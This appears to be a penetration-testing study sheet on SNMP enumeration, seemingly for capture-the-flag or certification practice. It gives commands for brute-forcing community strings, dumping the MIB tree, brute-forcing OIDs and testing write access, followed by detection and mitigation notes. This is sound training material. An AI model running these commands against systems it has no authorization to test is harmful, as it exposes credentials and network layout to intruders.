# 04 — SNMP Enumeration

> [!TLDR]
> **WHEN:** Port 161/UDP is open.
>
> **FLOW:** COMMUNITY BRUTE FORCE → SNMP WALK → OID ANALYSIS → CRED EXTRACTION
>
> **PRIMARY CHECKS:** `onesixtyone`, `snmpwalk`, `braa`, `nmap scripts`
>
> **GOAL:** Extract system info, user accounts, running processes, and network topology via Management Information Base (MIB).

---

## 🎯 OBJECTIVE

Exploit weak or default community strings (passwords) to read the MIB tree. This often reveals internal IP addresses, admin emails, installed software, and sometimes even flags or credentials stored in custom OIDs.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap Service & Script Scan
nmap -sU -p 161 --script snmp-info,snmp-brute,snmp-processes,snmp-netstat <TARGET_IP> -oA snmp_enum

# Community String Brute Force (Fast)
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <TARGET_IP>
```

## Manual

### Version Check

```bash
# Test common strings manually
snmpwalk -v2c -c public <TARGET_IP>
snmpwalk -v2c -c private <TARGET_IP>
```

> [!CHECK]  
> **Look for:**
> - `public` (Read-Only default).
> - `private` (Read-Write default).
> - Hostname-based strings (e.g., `corp-snmp`).
> - SNMPv3 support (requires username/auth, harder to brute force).

---

# 🧭 02 — DECISION TREE

```text
                     SNMP PORT OPEN
                          │
                          ▼
                 Brute Force Community?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Found String?   Try Default (public/private)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              SNMP Walk       Move On
              (Full Dump)       │
                    │         FAIL
                    ▼           │
              Parse Output    Check Braa (OID Brute)
                    │           │
                    ▼           ▼
              Find Creds/Flags  Find Hidden OIDs
                    │           │
                    ▼           ▼
              Use Info for     Use Info for
              Further Attack   Further Attack
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Community String Brute Force

> [!WHEN]  
> No known community string.

### CHECK

```bash
# Verify UDP port is responsive
nmap -sU -p 161 <TARGET_IP>
```

### EXPLOIT

```bash
# Onesixtyone (Fastest)
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <TARGET_IP>

# Nmap Script
nmap -sU -p 161 --script snmp-brute <TARGET_IP>
```

### NEXT

If a string is found (e.g., `backup`), use it for **Vector 2**.

---

## Attack Vector 2 — Full MIB Walk (Information Extraction)

> [!WHEN]  
> Valid community string obtained.

### CHECK

```bash
# Basic walk
snmpwalk -v2c -c <COMMUNITY> <TARGET_IP>
```

### EXPLOIT

```bash
# Save full output for analysis
snmpwalk -v2c -c <COMMUNITY> <TARGET_IP> | tee snmp_full.txt

# Extract specific high-value OIDs
# System Contact (Admin Email)
snmpwalk -v2c -c <COMMUNITY> <TARGET_IP> 1.3.6.1.2.1.1.4.0

# Running Processes
snmpwalk -v2c -c <COMMUNITY> <TARGET_IP> 1.3.6.1.2.1.25.4.2.1.2

# Installed Software
snmpwalk -v2c -c <COMMUNITY> <TARGET_IP> 1.3.6.1.2.1.25.6.3.1.2

# Network Interfaces
snmpwalk -v2c -c <COMMUNITY> <TARGET_IP> 1.3.6.1.2.1.2.2.1.2
```

### VERIFY

Search output for:
- `@` (Email addresses).
- `HTB{` (Flags).
- `password` or `secret`.
- Internal IP addresses (10.x, 172.x, 192.168.x).

---

## Attack Vector 3 — OID Brute Forcing (Braa)

> [!WHEN]  
> Standard walk returns limited data; suspect hidden/custom OIDs.

### CHECK

```bash
# Install braa
sudo apt install braa
```

### EXPLOIT

```bash
# Bruteforce OIDs under .1.3.6.*
braa <COMMUNITY>@<TARGET_IP>:.1.3.6.*
```

### NEXT

Analyze output for non-standard OIDs that may contain custom scripts or flags.

---

## Attack Vector 4 — Write Access Abuse (Rare)

> [!WHEN]  
> Community string allows Read-Write (`rwcommunity`).

### CHECK

```bash
# Test write access
snmpset -v2c -c <COMMUNITY> <TARGET_IP> 1.3.6.1.2.1.1.5.0 s "Hacked"
```

### EXPLOIT

If writable, you can modify system configuration, change hostnames, or potentially execute commands if the SNMP daemon is misconfigured to trigger scripts on change.

---

# 🧪 04 — VERIFICATION

After extraction:

```bash
# Verify admin email
grep -i "@" snmp_full.txt

# Verify running processes
grep -i "process" snmp_full.txt

# Verify flags
grep -i "HTB{" snmp_full.txt
```

> [!SUCCESS]  
> You have mapped the device's internal state and identified potential pivot points.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> SNMP reads are generally passive. If you performed writes, revert changes.

```bash
# Revert hostname change
snmpset -v2c -c <COMMUNITY> <TARGET_IP> 1.3.6.1.2.1.1.5.0 s "<ORIGINAL_HOSTNAME>"
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
SNMP ENUM
│
├── Brute Force Community (onesixtyone)
├── SNMP Walk (snmpwalk)
├── Parse Output (Emails/Procs/IPs)
├── OID Brute Force (braa)
└── Extract Flags/Creds
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Brute Force|`onesixtyone -c <WORDLIST> <IP>`|
|Full Walk|`snmpwalk -v2c -c <COMM> <IP>`|
|Admin Email|`snmpwalk -v2c -c <COMM> <IP> 1.3.6.1.2.1.1.4.0`|
|Processes|`snmpwalk -v2c -c <COMM> <IP> 1.3.6.1.2.1.25.4.2.1.2`|
|OID Brute|`braa <COMM>@<IP>:.1.3.6.*`|
|Nmap Scan|`nmap -sU -p 161 --script snmp-* <IP>`|
|Write Test|`snmpset -v2c -c <COMM> <IP> <OID> s "Value"`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Community Brute|High volume UDP requests|Use strong, complex community strings|
|Info Disclosure|SNMP queries from unknown IPs|Restrict access via ACLs|
|Write Access|Unexpected snmpset commands|Disable RW community; Use SNMPv3|
|Plain Text Auth|Packet capture|Use SNMPv3 with encryption|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **SNMP is a goldmine for internal recon.** It doesn't just give you a shell; it gives you the map of the network, the admin's email, and the software versions running on every interface.

> [!TLDR]  
> **1. Brute Force Community → 2. SNMP Walk → 3. Grep for Emails/IPs/Flags → 4. Braa if stuck → 5. Map Network.**

---

Next: **05_NFS**?